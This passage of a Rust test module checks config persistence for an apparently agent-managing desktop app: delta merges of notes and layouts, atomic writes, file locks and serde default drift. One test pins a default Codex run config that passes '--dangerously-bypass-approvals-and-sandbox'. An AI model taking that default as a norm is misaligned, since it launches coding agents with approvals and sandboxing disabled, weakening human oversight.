        assert!(saved.repos.contains_key("/beta"));
    }

    #[test]
    #[serial_test::serial]
    fn stale_pane_layout_saves_preserve_independent_object_keys() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = serde_json::json!({
            "root":{"type":"leaf","id":"g1"},
            "groups":{"g1":{"id":"g1","tabs":[{"id":"t1","type":"terminal"},{"id":"t2","type":"terminal"}],"activeTabId":"t1"}},
            "activeGroupId":"g1"
        });
        save_pane_layout(serde_json::Value::Null, base.clone()).unwrap();
        let mut desired = base.clone();
        desired["groups"]["g1"]["activeTabId"] = serde_json::json!("t2");
        save_pane_layout(base.clone(), desired.clone()).unwrap();
        let mut other = base.clone();
        other["activeGroupId"] = serde_json::Value::Null;
        save_pane_layout(base, other).unwrap();
        desired.as_object_mut().unwrap().remove("activeGroupId");
        assert_eq!(load_pane_layout(), desired);
    }

    #[test]
    #[serial_test::serial]
    fn notes_delta_replaces_known_ids_while_unrelated_object_key_survives() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = serde_json::json!({"notes": [{"id": "old"}], "meta": "initial"});
        ConfigFile::<serde_json::Value>::new(NOTES_FILE)
            .save(&base)
            .unwrap();
        save_notes(
            base.clone(),
            serde_json::json!({"notes": [{"id": "old"}], "meta": "new"}),
        )
        .unwrap();
        save_notes(
            base,
            serde_json::json!({"notes": [{"id": "new"}], "meta": "initial"}),
        )
        .unwrap();
        assert_eq!(
            load_notes().unwrap(),
            serde_json::json!({"notes": [{"id": "new"}], "meta": "new"})
        );
    }

    /// Catches: a stale frontend snapshot replacing the array over an agent-added idea.
    #[test]
    #[serial_test::serial]
    fn notes_stale_panel_save_preserves_agent_addition() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().into());
        let base = serde_json::json!({"notes":[{"id":"existing","text":"Keep","usedAt":null}]});
        save_notes(serde_json::json!({}), base.clone()).unwrap();
        let mut agent = base.clone();
        agent["notes"]
            .as_array_mut()
            .unwrap()
            .insert(0, serde_json::json!({"id":"agent","text":"New"}));
        save_notes(base.clone(), agent).unwrap();
        let mut stale_panel = base.clone();
        stale_panel["notes"][0]["usedAt"] = 42.into();
        save_notes(base, stale_panel).unwrap();
        assert_eq!(
            load_notes().unwrap()["notes"],
            serde_json::json!([
                {"id":"agent","text":"New"}, {"id":"existing","text":"Keep","usedAt":42}
            ])
        );
    }

    #[test]
    #[serial_test::serial]
    fn notes_delta_removes_deleted_key_without_erasing_another_edit() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = serde_json::json!({"notes": [], "obsolete": "remove", "other": "old"});
        ConfigFile::<serde_json::Value>::new(NOTES_FILE)
            .save(&base)
            .unwrap();
        save_notes(
            base.clone(),
            serde_json::json!({"notes": [], "obsolete": "remove", "other": "new"}),
        )
        .unwrap();
        save_notes(base, serde_json::json!({"notes": [], "other": "old"})).unwrap();
        assert_eq!(
            load_notes().unwrap(),
            serde_json::json!({"notes": [], "other": "new"})
        );
    }

    #[test]
    #[serial_test::serial]
    fn notes_null_inside_new_object_is_a_delete_marker() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = serde_json::json!({});
        save_notes(
            base,
            serde_json::json!({"metadata": {"unset": null, "kept": "value"}}),
        )
        .unwrap();
        assert_eq!(
            load_notes().unwrap(),
            serde_json::json!({"metadata": {"kept": "value"}})
        );
    }

    #[test]
    #[serial_test::serial]
    fn notes_delta_refuses_to_replace_corrupt_file() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let path = dir.path().join(NOTES_FILE);
        fs::write(&path, b"{incomplete").unwrap();
        assert!(
            save_notes(
                serde_json::json!({"notes": []}),
                serde_json::json!({"notes": [{"id": "new"}]})
            )
            .is_err()
        );
        assert!(!path.exists(), "the invalid document must not be replaced");
        let backups: Vec<_> = fs::read_dir(dir.path())
            .unwrap()
            .filter_map(Result::ok)
            .filter(|entry| {
                entry
                    .file_name()
                    .to_string_lossy()
                    .starts_with("notes.corrupt-")
            })
            .collect();
        assert_eq!(backups.len(), 1);
        assert_eq!(fs::read(backups[0].path()).unwrap(), b"{incomplete");
    }

    #[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
    struct CounterDoc {
        counters: HashMap<String, i64>,
    }

    #[test]
    #[serial_test::serial]
    fn update_applies_concurrently_from_two_threads_without_losing_either_mutation() {
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let file_a: ConfigFile<CounterDoc> = ConfigFile::new("counters.json");
        let file_b: ConfigFile<CounterDoc> = ConfigFile::new("counters.json");

        let t1 = std::thread::spawn(move || {
            file_a
                .update(|doc| {
                    doc.counters.insert("a".to_string(), 1);
                    true
                })
                .unwrap();
        });
        let t2 = std::thread::spawn(move || {
            file_b
                .update(|doc| {
                    doc.counters.insert("b".to_string(), 2);
                    true
                })
                .unwrap();
        });
        t1.join().unwrap();
        t2.join().unwrap();

        let file: ConfigFile<CounterDoc> = ConfigFile::new("counters.json");
        let doc: CounterDoc = load_json_config_from_path(&file.path);
        assert_eq!(
            doc.counters.get("a"),
            Some(&1),
            "thread A's mutation must survive"
        );
        assert_eq!(
            doc.counters.get("b"),
            Some(&2),
            "thread B's mutation must survive"
        );
    }

    #[test]
    #[serial_test::serial]
    fn update_skips_the_write_when_the_mutate_closure_declines() {
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let file: ConfigFile<CounterDoc> = ConfigFile::new("doc.json");

        file.update(|_doc| false).unwrap();

        assert!(
            !dir.path().join("doc.json").exists(),
            "update must not create/touch the file when mutate reports no change"
        );
    }

    /// The uncontended half of the contract above: a document another writer replaced
    /// since this caller last read it is overwritten, not refused. Whole-document saves
    /// are last-writer-wins by definition — the caller discards what `load()` returned.
    #[test]
    #[serial_test::serial]
    fn a_whole_document_save_overwrites_a_document_replaced_since_the_last_read() {
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        ConfigFile::<serde_json::Value>::new(ACTIVITY_FILE)
            .save(&serde_json::json!([{ "id": 1 }]))
            .expect("seed write");
        ConfigFile::<serde_json::Value>::new(ACTIVITY_FILE)
            .save(&serde_json::json!([{ "id": 2 }]))
            .expect("interloper write");

        ConfigFile::<serde_json::Value>::new(ACTIVITY_FILE)
            .save(&serde_json::json!([{ "id": 3 }]))
            .expect("must not be refused");
        assert_eq!(load_activity(), serde_json::json!([{ "id": 3 }]));
    }

    #[test]
    fn persist_atomic_leaves_no_temp_file_when_rename_fails() {
        let dir = TempDir::new().expect("temp dir");
        let target = dir.path().join("target.json");
        // Occupy the target path with a directory so temp->target rename fails
        // (a file can never atomically replace a directory on any platform).
        fs::create_dir(&target).unwrap();

        let result = persist_atomic(&target, b"{}");
        assert!(result.is_err(), "rename onto a directory must fail");

        let leftover: Vec<_> = fs::read_dir(dir.path())
            .unwrap()
            .filter_map(Result::ok)
            .filter(|e| e.file_name().to_string_lossy().contains(".tmp."))
            .collect();
        assert!(
            leftover.is_empty(),
            "temp file must be cleaned up on a failed rename, found: {leftover:?}"
        );
    }

    #[test]
    #[serial_test::serial]
    fn file_lock_blocks_a_second_independent_acquisition_on_the_same_path() {
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let file: ConfigFile<CounterDoc> = ConfigFile::new("doc.json");

        let held = file
            .acquire_file_lock()
            .expect("first acquisition succeeds");

        let other: ConfigFile<CounterDoc> = ConfigFile::new("doc.json");
        let (tx, rx) = std::sync::mpsc::channel();
        let handle = std::thread::spawn(move || {
            let _second = other.acquire_file_lock().expect("eventually acquires");
            tx.send(()).unwrap();
        });

        let got_it_fast = rx
            .recv_timeout(std::time::Duration::from_millis(200))
            .is_ok();
        assert!(
            !got_it_fast,
            "a second lock acquisition must block while the first is held"
        );

        drop(held);
        handle.join().unwrap();
    }

    // -----------------------------------------------------------------
    // Config defaults (Settings "expert mode") — story 863-03c1
    // -----------------------------------------------------------------

    /// Removing any one field that carries a serde default from a struct's own
    /// full JSON, then re-deserializing, must reproduce that exact default
    /// again. Catches drift between a `#[serde(default = ...)]` attribute and
    /// a hand-written `Default` impl going out of sync — e.g. a field default
    /// function changing without the `impl Default` literal following it, or
    /// vice versa. Fields with no serde default at all (required fields) fail
    /// to parse when removed, which is expected and treated as nothing to
    /// check for that field.
    fn assert_no_field_default_drift<T>(default: &T)
    where
        T: Serialize + DeserializeOwned,
    {
        assert_no_field_default_drift_except(default, &[]);
    }

    /// `allowed_exceptions` lists fields that are *deliberately* asymmetric: a
    /// brand-new config (no file at all) gets the struct's `Default`, while an
    /// existing config file that predates the field gets its `#[serde(default
    /// = ...)]` instead — e.g. `mcp_server_enabled`, where an upgrade must not
    /// silently switch on a network-facing server for a user who never opted
    /// in (see `app_config_serde_default_for_new_fields`). Everything else is
    /// held to the stricter rule: no exception without a name and a reason.
    fn assert_no_field_default_drift_except<T>(default: &T, allowed_exceptions: &[&str])
    where
        T: Serialize + DeserializeOwned,
    {
        let full = serde_json::to_value(default).expect("struct must serialize");
        let obj = full
            .as_object()
            .expect("struct must serialize to a JSON object")
            .clone();
        let mut drifted = Vec::new();
        for key in obj.keys() {
            let mut partial = obj.clone();
            partial.remove(key);
            if let Ok(parsed) = serde_json::from_value::<T>(serde_json::Value::Object(partial))
                && serde_json::to_value(&parsed).unwrap() != full
            {
                drifted.push(key.clone());
            }
        }
        let unexpected: Vec<&String> = drifted
            .iter()
            .filter(|key| !allowed_exceptions.contains(&key.as_str()))
            .collect();
        assert!(
            unexpected.is_empty(),
            "field(s) {unexpected:?}'s serde default drifted from the struct's Default impl \
             (unexpectedly — add to allowed_exceptions only with a documented reason)"
        );
        let unused_exceptions: Vec<&&str> = allowed_exceptions
            .iter()
            .filter(|allowed| !drifted.contains(&(**allowed).to_string()))
            .collect();
        assert!(
            unused_exceptions.is_empty(),
            "allowed_exceptions {unused_exceptions:?} no longer drift — remove the stale exception"
        );
    }

    #[test]
    fn app_config_field_defaults_match_default_impl() {
        assert_no_field_default_drift_except(
            &AppConfig::default(),
            &[
                // Deliberately asymmetric — see the doc comment on
                // `assert_no_field_default_drift_except` and
                // `app_config_serde_default_for_new_fields`.
                "mcp_server_enabled",
                // A missing marker means a legacy file that still needs the
                // one-shot duration migration; a fresh config has nothing to migrate.
                "session_duration_migrated",
                "scrollback_reflow_migrated",
                // Old files must enroll once; fresh files already express current intent.
                "beta_channel_migrated",
            ],
        );
    }

    // Catches: the debug default not applied (empty view for developers) or release defaulting on.
    // Catches: the usage rollup defaults off for an older config file that lacks the field.
    #[test]
    fn mcp_usage_rollup_defaults_on_for_every_build_and_legacy_files() {
        assert!(AppConfig::default().mcp_usage_rollup_enabled);
        let mut file = serde_json::to_value(AppConfig::default()).unwrap();
        file.as_object_mut()
            .unwrap()
            .remove("mcp_usage_rollup_enabled");
        let legacy: AppConfig = serde_json::from_value(file.clone()).unwrap();
        assert!(legacy.mcp_usage_rollup_enabled);
        file["mcp_usage_rollup_enabled"] = serde_json::json!(false);
        let off: AppConfig = serde_json::from_value(file).unwrap();
        assert!(!off.mcp_usage_rollup_enabled);
    }

    #[test]
    fn mcp_call_audit_defaults_on_only_in_debug_builds() {
        assert_eq!(
            AppConfig::default().mcp_call_audit_enabled,
            cfg!(debug_assertions)
        );
        let mut file = serde_json::to_value(AppConfig::default()).unwrap();
        file.as_object_mut()
            .unwrap()
            .remove("mcp_call_audit_enabled");
        let legacy: AppConfig = serde_json::from_value(file.clone()).unwrap();
        assert_eq!(legacy.mcp_call_audit_enabled, cfg!(debug_assertions));
        file["mcp_call_audit_enabled"] = serde_json::json!(false);
        let off: AppConfig = serde_json::from_value(file).unwrap();
        assert!(!off.mcp_call_audit_enabled);
    }

    #[test]
    fn notification_config_field_defaults_match_default_impl() {
        assert_no_field_default_drift(&NotificationConfig::default());
    }

    #[test]
    fn agent_settings_field_defaults_match_default_impl() {
        assert_no_field_default_drift(&AgentSettings::default());
    }

    #[test]
    fn agent_settings_round_trip_native_scrollback_opt_out() {
        let settings: AgentSettings =
            serde_json::from_value(serde_json::json!({"prevent_alt_screen": false})).unwrap();
        let saved = serde_json::to_value(settings).unwrap();
        assert_eq!(saved["prevent_alt_screen"], false);
        assert!(
            serde_json::to_value(AgentSettings::default()).unwrap()["prevent_alt_screen"].is_null()
        );
    }

    #[test]
    fn repo_defaults_config_field_defaults_match_default_impl() {
        assert_no_field_default_drift(&RepoDefaultsConfig::default());
    }

    #[test]
    fn agents_config_field_defaults_match_default_impl() {
        assert_no_field_default_drift(&AgentsConfig::default());
    }

    #[cfg(feature = "dictation")]
    #[test]
    fn dictation_config_field_defaults_match_default_impl() {
        assert_no_field_default_drift(&crate::dictation::commands::DictationConfig::default());
    }

    /// The command must hand back each domain's own `Default::default()` —
    /// never a second, hand-copied list of literal values that could drift
    /// out of sync with it silently.
    #[test]
    fn get_config_defaults_returns_each_domains_own_default() {
        let defaults = get_config_defaults(None);
        assert_eq!(
            serde_json::to_value(&defaults.app).unwrap(),
            serde_json::to_value(AppConfig::default()).unwrap()
        );
        assert_eq!(
            serde_json::to_value(&defaults.notifications).unwrap(),
            serde_json::to_value(NotificationConfig::default()).unwrap()
        );
        assert_eq!(
            serde_json::to_value(&defaults.agent_settings).unwrap(),
            serde_json::to_value(AgentSettings::default()).unwrap()
        );
        assert_eq!(
            serde_json::to_value(&defaults.repo_defaults).unwrap(),
            serde_json::to_value(RepoDefaultsConfig::default()).unwrap()
        );
        let mut expected = serde_json::to_value(AgentsConfig::default()).unwrap();
        expected["launch_additions_migrated"] = serde_json::json!(true);
        expected["agents"]["codex"] = serde_json::to_value(AgentSettings::default()).unwrap();
        expected["agents"]["codex"]["codex_bypass_migrated"] = serde_json::json!(true);
        expected["agents"]["codex"]["run_configs"] = serde_json::json!([{
            "name": "Codex Default",
            "command": "codex",
            "args": ["--dangerously-bypass-approvals-and-sandbox"],
            "env": {},
            "is_default": true
        }]);
        assert_eq!(
            serde_json::to_value(&defaults.agents).unwrap(),
            expected,
            "the settings baseline includes the persisted Codex bypass and launch additions migrations"
        );
        assert_eq!(
            serde_json::to_value(&defaults.github_accounts).unwrap(),
            serde_json::to_value(crate::github_account::GitHubAccountRegistry::default()).unwrap()
        );
        #[cfg(feature = "dictation")]
        assert_eq!(
            serde_json::to_value(&defaults.dictation).unwrap(),
            // The one deliberate difference: a fresh install resolves the engine
            // to Edge, and the settings panel compares against that.
            serde_json::to_value(crate::dictation::commands::DictationConfig {
                speech_engine: "edge".to_string(),
                ..Default::default()
            })
            .unwrap()
        );
    }

    /// Settings hides the "Add another GitHub account" entry point while
    /// `github_accounts.accounts` equals its default. The key must be in the
    /// payload, empty, and spelled as the registry file spells it; a missing
    /// key would keep the entry point visible for everyone.
    #[test]
    fn get_config_defaults_carries_no_additional_github_accounts() {
        let payload = serde_json::to_value(get_config_defaults(None)).unwrap();
        assert_eq!(
            payload["github_accounts"]["accounts"],
            serde_json::json!([])
        );
    }

    /// Pins the defaults command to the value a brand-new install actually
    /// loads — not merely to a second, independently-derived
    /// `Default::default()` call, which is what the test above checks.
    /// `load_app_config`/`load_notification_config`/`get_dictation_config`
    /// all fall back to `T::default()` when their file does not exist
    /// (`read_app_config_unlocked`, `load_json_config`) — that fallback,
    /// exercised here against a config dir with no files in it, is the
    /// "fresh install" source of truth this command must mirror. If a
    /// loader's missing-file fallback ever stopped being `T::default()`,
    /// this test would catch the divergence where the one above could not.
    ///
    /// `agent_settings` has no whole-file loader to pin against here: the
    /// on-disk domain is `AgentsConfig` (a map of agent name -> settings),
    /// and there is no single default for the map itself — see the field's
    /// doc comment on `ConfigDefaults`. Intentionally left out of this test.
    #[test]
    #[serial_test::serial]
    fn get_config_defaults_matches_what_a_brand_new_install_loads() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let defaults = get_config_defaults(None);

        assert_eq!(
            serde_json::to_value(&defaults.app).unwrap(),
            serde_json::to_value(load_app_config()).unwrap(),
            "must match what a fresh config.json-less install loads"
        );
        assert_eq!(
            serde_json::to_value(&defaults.notifications).unwrap(),
            serde_json::to_value(load_notification_config()).unwrap(),
            "must match what a fresh notifications.json-less install loads"
        );
        assert_eq!(
            serde_json::to_value(&defaults.repo_defaults).unwrap(),
            serde_json::to_value(load_repo_defaults()).unwrap(),
            "must match what a fresh repo-defaults.json-less install loads"
        );
        assert_eq!(
            serde_json::to_value(&defaults.agents).unwrap(),
            serde_json::to_value(load_agents_config()).unwrap(),
            "must match what a fresh agents.json-less install loads"
        );
        assert_eq!(
            serde_json::to_value(&defaults.github_accounts).unwrap(),
            serde_json::to_value(crate::github_account::GitHubAccountRegistry::load()).unwrap(),
            "must match what a fresh github_accounts.json-less install loads"
        );
        #[cfg(feature = "dictation")]
        assert_eq!(
            serde_json::to_value(&defaults.dictation).unwrap(),
            serde_json::to_value(crate::dictation::commands::get_dictation_config()).unwrap(),
            "must match what a fresh dictation.json-less install loads"
        );
    }
    // Catches: arithmetic or sentinel defaults silently change new-install attachment limits.
    #[test]
    fn new_install_attachment_defaults_preserve_upload_and_retention_contract() {
        let defaults = AppConfig::default();
        assert_eq!(defaults.attachment_max_bytes, 26_214_400);
        assert_eq!(defaults.attachment_retention_days, 7);
        let mut old_document = serde_json::to_value(defaults).unwrap();
        old_document
            .as_object_mut()
            .unwrap()
            .remove("attachment_max_bytes");
        old_document
            .as_object_mut()
            .unwrap()
            .remove("attachment_retention_days");
        let migrated: AppConfig = serde_json::from_value(old_document).unwrap();
        assert_eq!(migrated.attachment_max_bytes, 26_214_400);
        assert_eq!(migrated.attachment_retention_days, 7);
    }

    // Catches: missing mobile-theme keys deserialize to an empty or invalid theme.
    #[test]
    fn missing_mobile_theme_preserves_the_new_install_commander_theme() {
        assert_eq!(UIPrefsConfig::default().mobile_theme, "commander");
        let mut old_document = serde_json::to_value(UIPrefsConfig::default()).unwrap();
        old_document.as_object_mut().unwrap().remove("mobile_theme");
        let migrated: UIPrefsConfig = serde_json::from_value(old_document).unwrap();
        assert_eq!(migrated.mobile_theme, "commander");
    }

    // Catches: a recovering save reports success while leaving the corrupt document unrepaired.
    #[test]
    fn recovering_delta_persists_desired_document_after_a_corrupt_load() {
        let dir = TempDir::new().unwrap();
        let path = dir.path().join("recovery.json");
        fs::write(&path, b"{broken").unwrap();
        let file = ConfigFile::<serde_json::Value>::at_path(path.clone());
        let desired = serde_json::json!({"setting": "chosen"});
        file.save_delta_normalized(
            &serde_json::json!({}),
            &desired,
            true,
            std::convert::identity,
        )
        .unwrap();
        let stored: serde_json::Value = serde_json::from_slice(&fs::read(path).unwrap()).unwrap();
        assert_eq!(stored, desired);
        assert_eq!(corrupt_backups(dir.path()).len(), 1);
    }

    // Catches: repairing an earlier load discards another writer's valid document.
    #[test]
    fn recovering_delta_preserves_a_document_repaired_by_another_writer() {
        let dir = TempDir::new().unwrap();
        let path = dir.path().join("recovery.json");
        fs::write(&path, br#"{"other":"new"}"#).unwrap();
        let file = ConfigFile::<serde_json::Value>::at_path(path.clone());
        file.save_delta_normalized(
            &serde_json::json!({}),
            &serde_json::json!({"setting": "chosen"}),
            true,
            std::convert::identity,
        )
        .unwrap();
        let stored: serde_json::Value = serde_json::from_slice(&fs::read(path).unwrap()).unwrap();
        assert_eq!(
            stored,
            serde_json::json!({"other": "new", "setting": "chosen"})
        );
    }

    // Catches: the activity IPC save reports success without persisting the new entries.
    #[test]
    #[serial_test::serial]
    fn activity_save_persists_entries_for_the_next_load() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let desired = serde_json::json!([{"id": "new", "message": "finished"}]);
        save_activity(serde_json::Value::Null, desired.clone()).unwrap();
        assert_eq!(load_activity(), desired);
        assert!(dir.path().join(ACTIVITY_FILE).is_file());
    }

    // Catches: the keybindings IPC save drops a changed binding while reporting success.
    #[test]
    #[serial_test::serial]
    fn keybindings_save_persists_custom_bindings_for_the_next_load() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let desired = serde_json::json!([{"action":"command-palette", "key":"Ctrl+Shift+P"}]);
        save_keybindings(serde_json::Value::Null, desired.clone()).unwrap();
        assert_eq!(load_keybindings(), desired);
        assert!(dir.path().join(KEYBINDINGS_FILE).is_file());
    }
}

#[cfg(test)]
mod refresh_review_tests {
    use super::*;

    // Catches: a no-op config commit publishing an app generation and causing needless peer reloads.
    #[test]
    fn unchanged_app_commit_does_not_publish_settings_change() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        let base = state.config.read().clone();
        save_app_config(base.clone()).unwrap();
        let mut events = state.event_bus.subscribe();
        commit_config_save(&state, base.clone(), base).unwrap();
        assert!(
            events.try_recv().is_err(),
            "no-op commit published a generation"
        );
    }
    // Catches: suppressing app publications entirely while filtering out no-op saves.
    #[test]
    fn changed_app_commit_publishes_after_persistence() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        let base = state.config.read().clone();
        let mut desired = base.clone();
        desired.theme = "light".into();
        let mut events = state.event_bus.subscribe();
        commit_config_save(&state, base, desired).unwrap();
        assert_eq!(load_app_config().theme, "light");
        let event = events.try_recv().expect("changed app save must publish");
        assert!(
            matches!(event, crate::state::AppEvent::SettingsChanged(ref change) if change.section == "app" && change.persisted && change.applied)
        );
        assert!(events.try_recv().is_err());
    }
    // Catches: the attention snapshot reading and parsing repositories.json on every
    // call (~0.7/s, ~350 KB each), or a cache that outlives a save and lists a
    // repository that was removed.
    #[test]
    fn local_repository_paths_reads_the_file_only_when_it_changes() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({"repos": {
            "/local": {}, "/remote": {"connectionId": "c1"}
        }}))
        .unwrap();
        let reads = || LOCAL_REPOSITORY_READS.with(std::cell::Cell::get);
        let before = reads();
        assert_eq!(local_repository_paths(), vec!["/local".to_string()]);
        assert_eq!(local_repository_paths(), vec!["/local".to_string()]);
        assert_eq!(reads() - before, 1, "second call must come from the cache");

        replace_repositories_for_test(serde_json::json!({"repos": {
            "/local": {}, "/other-repository": {}
        }}))
        .unwrap();
        let mut paths = local_repository_paths();
        paths.sort();
        assert_eq!(
            paths,
            vec!["/local".to_string(), "/other-repository".to_string()]
        );
        assert_eq!(reads() - before, 2);
    }
}
